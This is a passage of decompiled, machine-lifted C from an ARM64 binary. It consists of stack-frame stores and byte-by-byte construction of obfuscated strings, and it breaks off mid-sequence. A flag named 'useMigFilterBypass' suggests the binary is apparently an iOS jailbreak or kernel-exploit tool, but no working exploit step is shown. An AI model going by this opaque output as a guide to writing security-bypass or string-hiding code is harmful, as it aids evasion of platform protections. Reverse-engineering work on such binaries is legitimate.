    uint64_t t_7978;
    uint64_t t_7994;
    uint64_t t_79a0;
    uint64_t t_79b0;
    uint64_t t_79f0;
    uint64_t t_7a28;
    uint64_t t_7ac4;
    uint64_t t_7af4;
    uint64_t t_7b0c;
    uint64_t t_7b14;
    uint64_t t_7b24;
    uint64_t t_7b44;
    uint64_t t_7c5c;
    uint64_t t_7cbc;
    uint64_t t_7e7c;
    uint64_t t_7f24;
    uint64_t t_7f6c;
    uint64_t t_8074;
    uint64_t t_8148;
    uint64_t t_8230;
    uint64_t t_82d4;
    uint64_t t_8338;
    uint64_t t_836c;
    uint64_t t_8394;
    uint64_t t_83a0;
    uint64_t t_83a8;
    uint64_t t_8654;
    uint64_t t_873c;
    uint64_t t_875c;
    uint64_t t_8770;
    uint64_t t_8794;
    uint64_t t_87d4;
    uint64_t t_8800;
    uint64_t t_888c;
    uint64_t t_88c0;
    uint64_t v8_8108;
    uint64_t v8_81b8;
    uint64_t v8_86a0;
    uint64_t v8_8708;
    uint64_t v8_87bc;
    uint64_t v8_88f8;
    uint64_t v8_8968;
L_1013c5e4c:;
    *(uint64_t *)(frame + 0xac) = useMigFilterBypass;  /* 0x1013c5e74 */
    *(uint64_t *)(frame + 0xb0) = self;  /* 0x1013c5e78 */
    *(uint64_t *)(frame + 0xb8) = initJ8cV5qN2x;  /* 0x1013c5e78 */
    *(uint64_t *)(frame + 0x750) = *(uint64_t *)(*(uint64_t *)(0x101930000 + 0xeb8));  /* 0x1013c5e88 */
    *(uint64_t *)(frame + 0x748) = 0x101fa51f0;  /* 0x1013c5e98 */
    *(uint64_t *)(frame + 0x744) = ((*(uint32_t *)(0x102083f28)) == 0x0 ? 1 : 0);  /* 0x1013c5eb0 */
    *(uint64_t *)(frame + 0x738) = 0x101fa2ae0;  /* 0x1013c5ec4 */
    *(uint64_t *)(frame + 0x734) = 0x123;  /* 0x1013c5ecc */
    *(uint64_t *)(frame + 0x728) = 0x101fa5200;  /* 0x1013c5ed8 */
    *(uint64_t *)(frame + 0x718) = 0x101fa2ae0;  /* 0x1013c5edc */
    *(uint64_t *)(frame + 0x714) = 0x18a;  /* 0x1013c5ee4 */
    *(uint64_t *)(frame + 0x708) = 0x101fa5210;  /* 0x1013c5ef0 */
    *(uint64_t *)(frame + 0x6f8) = 0x101fa5220;  /* 0x1013c5efc */
    *(uint64_t *)(frame + 0x6e8) = 0x101fa5230;  /* 0x1013c5f08 */
    *(uint64_t *)(frame + 0x6d8) = 0x101fa5240;  /* 0x1013c5f14 */
    *(uint64_t *)(frame + 0x6c8) = 0x101fa2ae0;  /* 0x1013c5f18 */
    *(uint64_t *)(frame + 0x6c4) = 0x18a;  /* 0x1013c5f24 */
    *(uint64_t *)(frame + 0x6b8) = 0x101fa5250;  /* 0x1013c5f28 */
    *(uint64_t *)(frame + 0x6a8) = 0x101fa5260;  /* 0x1013c5f34 */
    *(uint64_t *)(frame + 0x698) = 0x101fa2ae0;  /* 0x1013c5f38 */
    *(uint64_t *)(frame + 0x694) = 0x18a;  /* 0x1013c5f3c */
    *(uint64_t *)(frame + 0x688) = 0x101fa5270;  /* 0x1013c5f48 */
    *(uint64_t *)(frame + 0x678) = 0x101fa5280;  /* 0x1013c5f54 */
    *(uint64_t *)(frame + 0x668) = 0x101fa5290;  /* 0x1013c5f60 */
    *(uint64_t *)(frame + 0x658) = 0x101fa2ae0;  /* 0x1013c5f64 */
    *(uint64_t *)(frame + 0x654) = 0x18a;  /* 0x1013c5f68 */
    *(uint64_t *)(frame + 0x648) = 0x101fa52a0;  /* 0x1013c5f74 */
    *(uint64_t *)(frame + 0x638) = 0x101fa2ae0;  /* 0x1013c5f78 */
    *(uint64_t *)(frame + 0x634) = 0x18a;  /* 0x1013c5f84 */
    *(uint64_t *)(frame + 0x628) = 0x101fa52b0;  /* 0x1013c5f88 */
    *(uint64_t *)(frame + 0x618) = 0x101fa2ae0;  /* 0x1013c5f8c */
    *(uint64_t *)(frame + 0x614) = 0x18a;  /* 0x1013c5f90 */
    *(uint64_t *)(frame + 0x608) = 0x101fa52c0;  /* 0x1013c5f9c */
    *(uint64_t *)(frame + 0x5f8) = 0x101fa2ae0;  /* 0x1013c5fa0 */
    *(uint64_t *)(frame + 0x5f4) = 0x189;  /* 0x1013c5fa8 */
    *(uint64_t *)(frame + 0x5e8) = 0x101fa52d0;  /* 0x1013c5fb4 */
    *(uint64_t *)(frame + 0x5d8) = 0x101fa2ae0;  /* 0x1013c5fb8 */
    *(uint64_t *)(frame + 0x5d4) = 0x189;  /* 0x1013c5fbc */
    *(uint64_t *)(frame + 0x5c8) = 0x101fa52e0;  /* 0x1013c5fc8 */
    *(uint64_t *)(frame + 0x5b8) = 0x101fa2ae0;  /* 0x1013c5fcc */
    *(uint64_t *)(frame + 0x5b4) = 0x189;  /* 0x1013c5fd0 */
    *(uint64_t *)(frame + 0x5a8) = 0x101fa52f0;  /* 0x1013c5fdc */
    *(uint64_t *)(frame + 0x598) = 0x101fa2ae0;  /* 0x1013c5fe0 */
    *(uint64_t *)(frame + 0x594) = 0x189;  /* 0x1013c5fe4 */
    *(uint64_t *)(frame + 0x588) = 0x101fa5300;  /* 0x1013c5ff0 */
    *(uint64_t *)(frame + 0x578) = 0x101fa2ae0;  /* 0x1013c5ff4 */
    *(uint64_t *)(frame + 0x574) = 0x189;  /* 0x1013c5ff8 */
    *(uint64_t *)(frame + 0x568) = 0x101fa2ae0;  /* 0x1013c5ffc */
    *(uint64_t *)(frame + 0x564) = 0x140;  /* 0x1013c6004 */
    *(uint64_t *)(frame + 0x558) = 0x101fa5310;  /* 0x1013c6010 */
    *(uint64_t *)(frame + 0x548) = 0x101fa5320;  /* 0x1013c601c */
    *(uint64_t *)(frame + 0x538) = 0x101fa2ae0;  /* 0x1013c6020 */
    *(uint64_t *)(frame + 0x534) = 0x151;  /* 0x1013c6028 */
    *(uint64_t *)(frame + 0x528) = 0x101fa5330;  /* 0x1013c6034 */
    *(uint64_t *)(frame + 0x518) = 0x101fa5340;  /* 0x1013c6040 */
    *(uint64_t *)(frame + 0x508) = 0x101fa5350;  /* 0x1013c604c */
    *(uint64_t *)(frame + 0x4f8) = 0x101fa2ae0;  /* 0x1013c6050 */
    *(uint64_t *)(frame + 0x4f4) = 0x151;  /* 0x1013c605c */
    *(uint64_t *)(frame + 0x4e8) = 0x101fa5360;  /* 0x1013c6060 */
    *(uint64_t *)(frame + 0x4d8) = 0x101fa5370;  /* 0x1013c606c */
    *(uint64_t *)(frame + 0x4c8) = 0x101fa2ae0;  /* 0x1013c6070 */
    *(uint64_t *)(frame + 0x4c4) = 0x151;  /* 0x1013c6074 */
    *(uint64_t *)(frame + 0x4b8) = 0x101fa2ae0;  /* 0x1013c6078 */
    *(uint64_t *)(frame + 0x4b4) = 0x14b;  /* 0x1013c6080 */
    *(uint64_t *)(frame + 0x4a8) = 0x101fa2ae0;  /* 0x1013c6084 */
    *(uint64_t *)(frame + 0x4a4) = 0x14e;  /* 0x1013c608c */
    *(uint64_t *)(frame + 0x498) = 0x101fa5380;  /* 0x1013c6098 */
    *(uint64_t *)(frame + 0x488) = 0x101fa2ae0;  /* 0x1013c609c */
    *(uint64_t *)(frame + 0x484) = 0x151;  /* 0x1013c60a0 */
    *(uint64_t *)(frame + 0x478) = 0x101fa5390;  /* 0x1013c60ac */
    *(uint64_t *)(frame + 0x468) = 0x101fa53a0;  /* 0x1013c60b8 */
    *(uint64_t *)(frame + 0x458) = 0x101fa2ae0;  /* 0x1013c60bc */
    *(uint64_t *)(frame + 0x454) = 0x151;  /* 0x1013c60c0 */
    *(uint64_t *)(frame + 0x448) = 0x101fa53b0;  /* 0x1013c60d4 */
    *(uint64_t *)(frame + 0x438) = 0x101fa53c0;  /* 0x1013c60d8 */
    *(uint64_t *)(frame + 0x428) = 0x101fa2ae0;  /* 0x1013c60dc */
    *(uint64_t *)(frame + 0x424) = 0x189;  /* 0x1013c60e0 */
    *(uint64_t *)(frame + 0x418) = 0x101fa53d0;  /* 0x1013c60ec */
    *(uint64_t *)(frame + 0x408) = 0x101fa53e0;  /* 0x1013c60f8 */
    *(uint64_t *)(frame + 0x3f8) = 0x101fa2ae0;  /* 0x1013c60fc */
    *(uint64_t *)(frame + 0x3f4) = 0x157;  /* 0x1013c6104 */
    *(uint64_t *)(frame + 0x3e8) = 0x101fa2ae0;  /* 0x1013c6108 */
    *(uint64_t *)(frame + 0x3e4) = 0x158;  /* 0x1013c6110 */
    *(uint64_t *)(frame + 0x3d8) = 0x101fa53f0;  /* 0x1013c611c */
    *(uint64_t *)(frame + 0x3c8) = 0x101fa2ae0;  /* 0x1013c6120 */
    *(uint64_t *)(frame + 0x3c4) = 0x15a;  /* 0x1013c6128 */
    *(uint64_t *)(frame + 0x3b8) = 0x101fa5400;  /* 0x1013c6134 */
    *(uint64_t *)(frame + 0x3a8) = 0x101fa5410;  /* 0x1013c6140 */
    *(uint64_t *)(frame + 0x398) = 0x101fa2ae0;  /* 0x1013c6144 */
    *(uint64_t *)(frame + 0x394) = 0x188;  /* 0x1013c614c */
    *(uint64_t *)(frame + 0x388) = 0x101fa5420;  /* 0x1013c6158 */
    *(uint64_t *)(frame + 0x378) = 0x101fa2ae0;  /* 0x1013c615c */
    *(uint64_t *)(frame + 0x374) = 0x15f;  /* 0x1013c6164 */
    *(uint64_t *)(frame + 0x368) = 0x101fa2ae0;  /* 0x1013c6168 */
    *(uint64_t *)(frame + 0x364) = 0x160;  /* 0x1013c6170 */
    *(uint64_t *)(frame + 0x358) = 0x101fa5430;  /* 0x1013c617c */
    *(uint64_t *)(frame + 0x348) = 0x101fa2ae0;  /* 0x1013c6180 */
    *(uint64_t *)(frame + 0x344) = 0x162;  /* 0x1013c6188 */
    *(uint64_t *)(frame + 0x338) = 0x101fa5440;  /* 0x1013c6194 */
    *(uint64_t *)(frame + 0x328) = 0x101fa5450;  /* 0x1013c61a0 */
    *(uint64_t *)(frame + 0x318) = 0x101fa5460;  /* 0x1013c61ac */
    *(uint64_t *)(frame + 0x308) = 0x101fa2ae0;  /* 0x1013c61b0 */
    *(uint64_t *)(frame + 0x304) = 0x166;  /* 0x1013c61b8 */
    *(uint64_t *)(frame + 0x2f8) = 0x101fa5470;  /* 0x1013c61c4 */
    *(uint64_t *)(frame + 0x2e8) = 0x101fa5480;  /* 0x1013c61d0 */
    *(uint64_t *)(frame + 0x2d8) = 0x101fa2ae0;  /* 0x1013c61d4 */
    *(uint64_t *)(frame + 0x2d4) = 0x16c;  /* 0x1013c61dc */
    *(uint64_t *)(frame + 0x2c8) = 0x101fa5490;  /* 0x1013c61e8 */
    *(uint64_t *)(frame + 0x2b8) = 0x101fa2ae0;  /* 0x1013c61ec */
    *(uint64_t *)(frame + 0x2b4) = 0x16c;  /* 0x1013c61f0 */
    *(uint64_t *)(frame + 0x2a8) = 0x101fa2ae0;  /* 0x1013c61f4 */
    *(uint64_t *)(frame + 0x2a4) = 0x187;  /* 0x1013c61fc */
    *(uint64_t *)(frame + 0x298) = 0x101fa54a0;  /* 0x1013c6208 */
    *(uint64_t *)(frame + 0x288) = 0x101fa2ae0;  /* 0x1013c620c */
    *(uint64_t *)(frame + 0x284) = 0x187;  /* 0x1013c6210 */
    *(uint64_t *)(frame + 0x278) = 0x101fa54b0;  /* 0x1013c621c */
    *(uint64_t *)(frame + 0x268) = 0x101fa2ae0;  /* 0x1013c6220 */
    *(uint64_t *)(frame + 0x264) = 0x187;  /* 0x1013c6224 */
    *(uint64_t *)(frame + 0x258) = 0x101fa54c0;  /* 0x1013c6230 */
    *(uint64_t *)(frame + 0x248) = 0x101fa2ae0;  /* 0x1013c6234 */
    *(uint64_t *)(frame + 0x244) = 0x187;  /* 0x1013c6238 */
    *(uint64_t *)(frame + 0x238) = 0x101fa54d0;  /* 0x1013c6244 */
    *(uint64_t *)(frame + 0x228) = 0x101fa2ae0;  /* 0x1013c6248 */
    *(uint64_t *)(frame + 0x224) = 0x187;  /* 0x1013c6254 */
    *(uint64_t *)(frame + 0x218) = 0x101fa54e0;  /* 0x1013c6258 */
    *(uint64_t *)(frame + 0x208) = 0x101fa2ae0;  /* 0x1013c625c */
    *(uint64_t *)(frame + 0x204) = 0x187;  /* 0x1013c6260 */
    *(uint64_t *)(frame + 0x1f8) = 0x101fa54f0;  /* 0x1013c626c */
    *(uint64_t *)(frame + 0x1e8) = 0x101fa5500;  /* 0x1013c6278 */
    *(uint64_t *)(frame + 0x1d8) = 0x101fa2ae0;  /* 0x1013c627c */
    *(uint64_t *)(frame + 0x1d4) = 0x187;  /* 0x1013c6280 */
    *(uint64_t *)(frame + 0x1c8) = 0x101fa5510;  /* 0x1013c628c */
    *(uint64_t *)(frame + 0x1b8) = 0x101fa2ae0;  /* 0x1013c6290 */
    *(uint64_t *)(frame + 0x1b4) = 0x187;  /* 0x1013c629c */
    *(uint64_t *)(frame + 0x1a8) = 0x101fa5520;  /* 0x1013c62a0 */
    *(uint64_t *)(frame + 0x198) = 0x101fa2ae0;  /* 0x1013c62a4 */
    *(uint64_t *)(frame + 0x194) = 0x187;  /* 0x1013c62a8 */
    *(uint64_t *)(frame + 0x188) = 0x101fa5530;  /* 0x1013c62b4 */
    *(uint64_t *)(frame + 0x178) = 0x101fa2ae0;  /* 0x1013c62b8 */
    *(uint64_t *)(frame + 0x174) = 0x187;  /* 0x1013c62bc */
    *(uint64_t *)(frame + 0x168) = 0x101fa5540;  /* 0x1013c62c8 */
    *(uint64_t *)(frame + 0x158) = 0x101fa2ae0;  /* 0x1013c62cc */
    *(uint64_t *)(frame + 0x154) = 0x181;  /* 0x1013c62d4 */
    *(uint64_t *)(frame + 0x148) = 0x101fa5550;  /* 0x1013c62e0 */
    *(uint64_t *)(frame + 0x138) = 0x101fa2ae0;  /* 0x1013c62e4 */
    *(uint64_t *)(frame + 0x134) = 0x187;  /* 0x1013c62e8 */
    *(uint64_t *)(frame + 0x124) = 0x184;  /* 0x1013c62f0 */
    *(uint64_t *)(frame + 0x128) = 0x101fa2ae0;  /* 0x1013c62fc */
    *(uint64_t *)(frame + 0x118) = 0x101fa5560;  /* 0x1013c6300 */
    *(uint64_t *)(frame + 0x108) = 0x101fa2ae0;  /* 0x1013c6304 */
    *(uint64_t *)(frame + 0x104) = 0x187;  /* 0x1013c6308 */
    *(uint64_t *)(frame + 0xf8) = 0x101fa2ae0;  /* 0x1013c630c */
    *(uint64_t *)(frame + 0xf4) = 0x187;  /* 0x1013c6310 */
    *(uint64_t *)(frame + 0xe8) = 0x101fa2ae0;  /* 0x1013c6314 */
    *(uint64_t *)(frame + 0xe4) = 0x188;  /* 0x1013c6318 */
    *(uint64_t *)(frame + 0xd8) = 0x101fa2ae0;  /* 0x1013c631c */
    *(uint64_t *)(frame + 0xd4) = 0x189;  /* 0x1013c6320 */
    *(uint64_t *)(frame + 0xc8) = 0x101fa2ae0;  /* 0x1013c6324 */
    *(uint64_t *)(frame + 0xc4) = 0x18a;  /* 0x1013c6328 */
    if (((*(uint32_t *)(0x102083f28)) == 0x0 ) goto L_1013c6334;  /* 0x1013c6330 */
    goto L_1013c76d4;  /* 0x1013c6330 */
    *(uint8_t *)(0x101fa0978) = (0xb9 & ~ 0xb8) | 0x0 ^ 0x6c;  /* 0x1013c636c */
    *(uint8_t *)(0x101fa0978 + 0x1) = 0xffffff6d;  /* 0x1013c6378 */
    *(uint8_t *)(0x101fa0978 + 0x2) = 0x61;  /* 0x1013c6384 */
    *(uint8_t *)(0x101fa0978 + 0x3) = 0x70;  /* 0x1013c6394 */
    *(uint8_t *)(0x101fa0978 + 0x4) = 0x59;  /* 0x1013c63ac */
    *(uint8_t *)(0x101fa0965) = 0x77;  /* 0x1013c63d4 */
    *(uint8_t *)(0x101fa0965 + 0x1) = 0x68;  /* 0x1013c63e4 */
    *(uint8_t *)(0x101fa0965 + 0x2) = 0x72;  /* 0x1013c63f4 */
    *(uint8_t *)(0x101fa0965 + 0x3) = 0x65;  /* 0x1013c6404 */
    *(uint8_t *)(0x101fa0965 + 0x4) = 0x7b;  /* 0x1013c641c */
    *(uint8_t *)(0x101fa0965 + 0x5) = (0x84 | ~ 0x1f) & 0x7f;  /* 0x1013c6438 */
    *(uint8_t *)(0x101fa0965 + 0x6) = 0x5f;  /* 0x1013c6448 */
    *(uint8_t *)(0x101fa0965 + 0x7) = 0xfffffffffffffff3;  /* 0x1013c645c */
    *(uint8_t *)(0x101fa0965 + 0x8) = 0x65;  /* 0x1013c6468 */
    *(uint8_t *)(0x101fa0965 + 0x9) = (0xa7 | ~ 0x2b) & 0x7b;  /* 0x1013c6484 */
    *(uint8_t *)(0x101fa0965 + 0xa) = 0xffffff75;  /* 0x1013c6490 */
    *(uint8_t *)(0x101fa0965 + 0xb) = 0x6d;  /* 0x1013c649c */
    *(uint8_t *)(0x101fa0965 + 0xc) = 0x75;  /* 0x1013c64b0 */
    *(uint8_t *)(0x101fa0965 + 0xd) = 0x30;  /* 0x1013c64cc */
    *(uint8_t *)(0x101fa0984) = 0x6d;  /* 0x1013c64e8 */
    *(uint8_t *)(0x101fa0984 + 0x1) = 0x65;  /* 0x1013c64f8 */
    *(uint8_t *)(0x101fa0984 + 0x2) = 0x6d;  /* 0x1013c6508 */
    *(uint8_t *)(0x101fa0984 + 0x3) = 0xc | (0xa2 & ~ 0x2e);  /* 0x1013c6528 */
    *(uint8_t *)(0x101fa0984 + 0x4) = (0x34 & ~ 0x5b) | 0x4b ^ 0xa;  /* 0x1013c654c */
    *(uint8_t *)(0x101fa0984 + 0x5) = 0x74;  /* 0x1013c655c */
    *(uint8_t *)(0x101fa0984 + 0x6) = 0x7;  /* 0x1013c6578 */
    *(uint8_t *)(0x101fa07c0) = 0x52;  /* 0x1013c6590 */
    *(uint8_t *)(0x101fa07c0 + 0x1) = 0x65;  /* 0x1013c659c */
    *(uint8_t *)(0x101fa07c0 + 0x2) = 0x6d;  /* 0x1013c65ac */
    *(uint8_t *)(0x101fa07c0 + 0x3) = 0x6f;  /* 0x1013c65bc */
    *(uint8_t *)(0x101fa07c0 + 0x4) = 0x7c;  /* 0x1013c65d0 */
    *(uint8_t *)(0x101fa07c0 + 0x5) = 0x65;  /* 0x1013c65e4 */
    *(uint8_t *)(0x101fa07c0 + 0x6) = 0x4f;  /* 0x1013c65f8 */
    *(uint8_t *)(0x101fa07c0 + 0x7) = (0xbc & ~ 0xdd) | 0x41;  /* 0x1013c6618 */
    *(uint8_t *)(0x101fa07c0 + 0x8) = 0xd3 & (0xbe | ~ 0xd2);  /* 0x1013c6634 */
    *(uint8_t *)(0x101fa07c0 + 0x9) = (0xca & ~ 0xa6) | 0x24;  /* 0x1013c6650 */
    *(uint8_t *)(0x101fa07c0 + 0xa) = 0x20;  /* 0x1013c665c */
    *(uint8_t *)(0x101fa07c0 + 0xb) = 0x6e;  /* 0x1013c6668 */
    *(uint8_t *)(0x101fa07c0 + 0xc) = (0xf2 & ~ 0x97) | 0x5;  /* 0x1013c6688 */
    *(uint8_t *)(0x101fa07c0 + 0xd) = 0x65;  /* 0x1013c6698 */
    *(uint8_t *)(0x101fa07c0 + 0xe) = 0x64;  /* 0x1013c66a8 */
    *(uint8_t *)(0x101fa07c0 + 0xf) = 0xbd & (0x4a | ~ 0x39);  /* 0x1013c66d0 */
    *(uint8_t *)(0x101fa07c0 + 0x10) = (0x6c & ~ 0x4c) | 0x0;  /* 0x1013c66e8 */
    *(uint8_t *)(0x101fa07c0 + 0x11) = 0x94 | (0x6a & ~ 0xf4);  /* 0x1013c6708 */
    *(uint8_t *)(0x101fa07c0 + 0x12) = (0x3d & ~ 0x27) | 0x2 ^ 0x74;  /* 0x1013c672c */
    *(uint8_t *)(0x101fa07c0 + 0x13) = 0x64;  /* 0x1013c674c */
    *(uint8_t *)(0x101fa07c0 + 0x14) = (0xe4 & ~ 0xad) | 0x9 ^ 0x28;  /* 0x1013c676c */
    *(uint8_t *)(0x101fa07c0 + 0x15) = 0x7a;  /* 0x1013c6784 */
    *(uint8_t *)(0x101fa07c0 + 0x16) = 0x92 | (0x9 & ~ 0x9b);  /* 0x1013c67a4 */
    *(uint8_t *)(0x101fa07c0 + 0x17) = 0x36;  /* 0x1013c67b4 */
    *(uint8_t *)(0x101fa07c0 + 0x18) = 0xb | (0xc4 & ~ 0xf);  /* 0x1013c67d8 */
    *(uint8_t *)(0x101fa07c0 + 0x19) = 0x65;  /* 0x1013c67e8 */
    *(uint8_t *)(0x101fa07c0 + 0x1a) = (0x5c & ~ 0xf8) | 0xa0 ^ 0x8b;  /* 0x1013c6808 */
    *(uint8_t *)(0x101fa07c0 + 0x1b) = (0x29 & ~ 0x79) | 0x50;  /* 0x1013c6820 */
    *(uint8_t *)(0x101fa07c0 + 0x1c) = 0x41;  /* 0x1013c682c */
    *(uint8_t *)(0x101fa07c0 + 0x1d) = 0xb8;  /* 0x1013c684c */
    *(uint8_t *)(0x101fa07c0 + 0x1e) = 0xffffffffffffffff;  /* 0x1013c6860 */
    *(uint8_t *)(0x101fa07c0 + 0x1f) = (0xab & ~ 0xc8) | 0x40;  /* 0x1013c687c */
    *(uint8_t *)(0x101fa07c0 + 0x20) = 0x61;  /* 0x1013c6888 */
    *(uint8_t *)(0x101fa07c0 + 0x21) = 0x70;  /* 0x1013c689c */
    *(uint8_t *)(0x101fa07c0 + 0x22) = 0x71;  /* 0x1013c68b0 */
    *(uint8_t *)(0x101fa07c0 + 0x23) = 0xdd & (0xa2 | ~ 0xc0);  /* 0x1013c68c8 */
    *(uint8_t *)(0x101fa07c0 + 0x24) = 0x7d;  /* 0x1013c68dc */
    *(uint8_t *)(0x101fa07c0 + 0x25) = 0x65;  /* 0x1013c68e8 */
    *(uint8_t *)(0x101fa07c0 + 0x26) = (0x37 & ~ 0xfd) | 0xc8 ^ 0xea;  /* 0x1013c690c */
    *(uint8_t *)(0x101fa07c0 + 0x27) = 0x6f;  /* 0x1013c6924 */
    *(uint8_t *)(0x101fa07c0 + 0x28) = (0x3e & ~ 0x2c) | 0x0 ^ 0x73;  /* 0x1013c6944 */
    *(uint8_t *)(0x101fa07c0 + 0x29) = 0x75;  /* 0x1013c694c */
    *(uint8_t *)(0x101fa07c0 + 0x2a) = 0x92;  /* 0x1013c6968 */
    *(uint8_t *)(0x101fa07c0 + 0x2b) = 0x7f;  /* 0x1013c697c */
    *(uint8_t *)(0x101fa07c0 + 0x2c) = 0x89;  /* 0x1013c6998 */
    *(uint8_t *)(0x101fa07c0 + 0x2d) = 0x20;  /* 0x1013c69a8 */
    *(uint8_t *)(0x101fa07c0 + 0x2e) = 0x63;  /* 0x1013c69b4 */
    *(uint8_t *)(0x101fa07c0 + 0x2f) = 0x7f;  /* 0x1013c69cc */
    *(uint8_t *)(0x101fa07c0 + 0x30) = 0x6e;  /* 0x1013c69d8 */
    *(uint8_t *)(0x101fa07c0 + 0x31) = 0x7c;  /* 0x1013c69f0 */
    *(uint8_t *)(0x101fa07c0 + 0x32) = (0x4a & ~ 0x2f) | 0x25;  /* 0x1013c6a08 */
    *(uint8_t *)(0x101fa07c0 + 0x33) = 0xbb;  /* 0x1013c6a24 */
    *(uint8_t *)(0x101fa07c0 + 0x34) = 0x74;  /* 0x1013c6a3c */
    *(uint8_t *)(0x101fa07c0 + 0x35) = 0x2e;  /* 0x1013c6a48 */
    *(uint8_t *)(0x101fa07c0 + 0x36) = 0x0;  /* 0x1013c6a60 */
    *(uint8_t *)(0x101fa0900) = 0x70;  /* 0x1013c6a74 */
    *(uint8_t *)(0x101fa0900 + 0x1) = 0x83 | (0x58 & ~ 0xd3);  /* 0x1013c6a90 */
    *(uint8_t *)(0x101fa0900 + 0x2) = 0x93 | (0x64 & ~ 0xf3);  /* 0x1013c6ab0 */
    *(uint8_t *)(0x101fa0900 + 0x3) = 0x72;  /* 0x1013c6ac0 */
    *(uint8_t *)(0x101fa0900 + 0x4) = 0x6d;  /* 0x1013c6ad8 */
    *(uint8_t *)(0x101fa0900 + 0x5) = 0x61;  /* 0x1013c6ae4 */
    *(uint8_t *)(0x101fa0900 + 0x6) = 0x88888864;  /* 0x1013c6af0 */
    *(uint8_t *)(0x101fa0900 + 0x7) = (0x21 & ~ 0x7e) | 0x5e;  /* 0x1013c6b04 */
    *(uint8_t *)(0x101fa0900 + 0x8) = 0x63;  /* 0x1013c6b14 */
    *(uint8_t *)(0x101fa0900 + 0x9) = 0x77;  /* 0x1013c6b28 */
    *(uint8_t *)(0x101fa0900 + 0xa) = 0x65;  /* 0x1013c6b38 */
    *(uint8_t *)(0x101fa0900 + 0xb) = 0xffffff61;  /* 0x1013c6b44 */
    *(uint8_t *)(0x101fa0900 + 0xc) = 0x7d;  /* 0x1013c6b58 */
    *(uint8_t *)(0x101fa0900 + 0xd) = 0x65;  /* 0x1013c6b68 */
    *(uint8_t *)(0x101fa0900 + 0xe) = 0x5f;  /* 0x1013c6b74 */
    *(uint8_t *)(0x101fa0900 + 0xf) = 0x73;  /* 0x1013c6b84 */
    *(uint8_t *)(0x101fa0900 + 0x10) = 0x75;  /* 0x1013c6b94 */
    *(uint8_t *)(0x101fa0900 + 0x11) = 0x73;  /* 0x1013c6ba0 */
    *(uint8_t *)(0x101fa0900 + 0x12) = 0x66666670;  /* 0x1013c6bac */
    *(uint8_t *)(0x101fa0900 + 0x13) = (0xe5 & ~ 0x80) | 0x0;  /* 0x1013c6bc4 */
    *(uint8_t *)(0x101fa0900 + 0x14) = 0x6e;  /* 0x1013c6bd4 */
    *(uint8_t *)(0x101fa0900 + 0x15) = 0x13;  /* 0x1013c6bec */
    *(uint8_t *)(0x101fa0900 + 0x16) = (0xe & ~ 0x6b) | 0x61;  /* 0x1013c6c04 */
    *(uint8_t *)(0x101fa0900 + 0x17) = 0x64;  /* 0x1013c6c14 */
    *(uint8_t *)(0x101fa0900 + 0x18) = 0x5f;  /* 0x1013c6c24 */
    *(uint8_t *)(0x101fa0900 + 0x19) = 0x81 | (0x58 & ~ 0xc9);  /* 0x1013c6c3c */
    *(uint8_t *)(0x101fa0900 + 0x1a) = 0x70;  /* 0x1013c6c4c */
    *(uint8_t *)(0x101fa0900 + 0x1b) = 0x14 | (0xeb & ~ 0x14);  /* 0x1013c6c74 */
    *(uint8_t *)(0x101fa0870) = 0xffffff4c;  /* 0x1013c6c88 */
    *(uint8_t *)(0x101fa0870 + 0x1) = 0x79;  /* 0x1013c6ca0 */
    *(uint8_t *)(0x101fa0870 + 0x2) = 0x8f;  /* 0x1013c6cb8 */
    *(uint8_t *)(0x101fa0870 + 0x3) = 0x65;  /* 0x1013c6cc4 */
    *(uint8_t *)(0x101fa0870 + 0x4) = 0x43;  /* 0x1013c6cd0 */
    *(uint8_t *)(0x101fa0870 + 0x5) = 0x90 | (0x2a & ~ 0xba);  /* 0x1013c6cec */
    *(uint8_t *)(0x101fa0870 + 0x6) = 0x6e;  /* 0x1013c6cf8 */
    *(uint8_t *)(0x101fa0870 + 0x7) = (0x51 & ~ 0x1c) | 0xc ^ 0x39;  /* 0x1013c6d18 */
    *(uint8_t *)(0x101fa0870 + 0x8) = 0x75;  /* 0x1013c6d30 */
    *(uint8_t *)(0x101fa0870 + 0x9) = 0x69;  /* 0x1013c6d3c */
    *(uint8_t *)(0x101fa0870 + 0xa) = 0xffffffffffffffef;  /* 0x1013c6d50 */
    *(uint8_t *)(0x101fa0870 + 0xb) = 0xda & (0x2f | ~ 0x4a);  /* 0x1013c6d70 */
    *(uint8_t *)(0x101fa0870 + 0xc) = 0x72;  /* 0x1013c6d7c */
    *(uint8_t *)(0x101fa0870 + 0xd) = 0x55555520;  /* 0x1013c6d88 */
    *(uint8_t *)(0x101fa0870 + 0xe) = 0x63;  /* 0x1013c6d98 */
    *(uint8_t *)(0x101fa0870 + 0xf) = (0xba & ~ 0xdb) | 0x41;  /* 0x1013c6db4 */
    *(uint8_t *)(0x101fa0870 + 0x10) = 0x6e;  /* 0x1013c6dc4 */
    *(uint8_t *)(0x101fa0870 + 0x11) = (0x65 & ~ 0x45) | 0x0;  /* 0x1013c6ddc */
    *(uint8_t *)(0x101fa0870 + 0x12) = (0x49 & ~ 0x3b) | 0x32;  /* 0x1013c6df8 */
    *(uint8_t *)(0x101fa0870 + 0x13) = (0xb3 & ~ 0xf3) | 0x40 ^ 0x35;  /* 0x1013c6e1c */
    *(uint8_t *)(0x101fa0870 + 0x14) = 0x6e;  /* 0x1013c6e2c */
    *(uint8_t *)(0x101fa0870 + 0x15) = (0x2d & ~ 0xd) | 0x0;  /* 0x1013c6e44 */
    *(uint8_t *)(0x101fa0870 + 0x16) = 0x74;  /* 0x1013c6e50 */
    *(uint8_t *)(0x101fa0870 + 0x17) = 0x68;  /* 0x1013c6e60 */
    *(uint8_t *)(0x101fa0870 + 0x18) = 0x7f;  /* 0x1013c6e74 */
    *(uint8_t *)(0x101fa0870 + 0x19) = 0x20;  /* 0x1013c6e80 */
    *(uint8_t *)(0x101fa0870 + 0x1a) = 0x65;  /* 0x1013c6e94 */
    *(uint8_t *)(0x101fa0870 + 0x1b) = (0xed & ~ 0x95) | 0x10;  /* 0x1013c6eb0 */
    *(uint8_t *)(0x101fa0870 + 0x1c) = (0x1c & ~ 0x6c) | 0x60;  /* 0x1013c6ec8 */
    *(uint8_t *)(0x101fa0870 + 0x1d) = 0x6c;  /* 0x1013c6ed8 */
    *(uint8_t *)(0x101fa0870 + 0x1e) = 0x6f;  /* 0x1013c6eec */
    *(uint8_t *)(0x101fa0870 + 0x1f) = (0x69 & ~ 0x7d) | 0x14 ^ 0x7d;  /* 0x1013c6f10 */
    *(uint8_t *)(0x101fa0870 + 0x20) = 0x74;  /* 0x1013c6f1c */
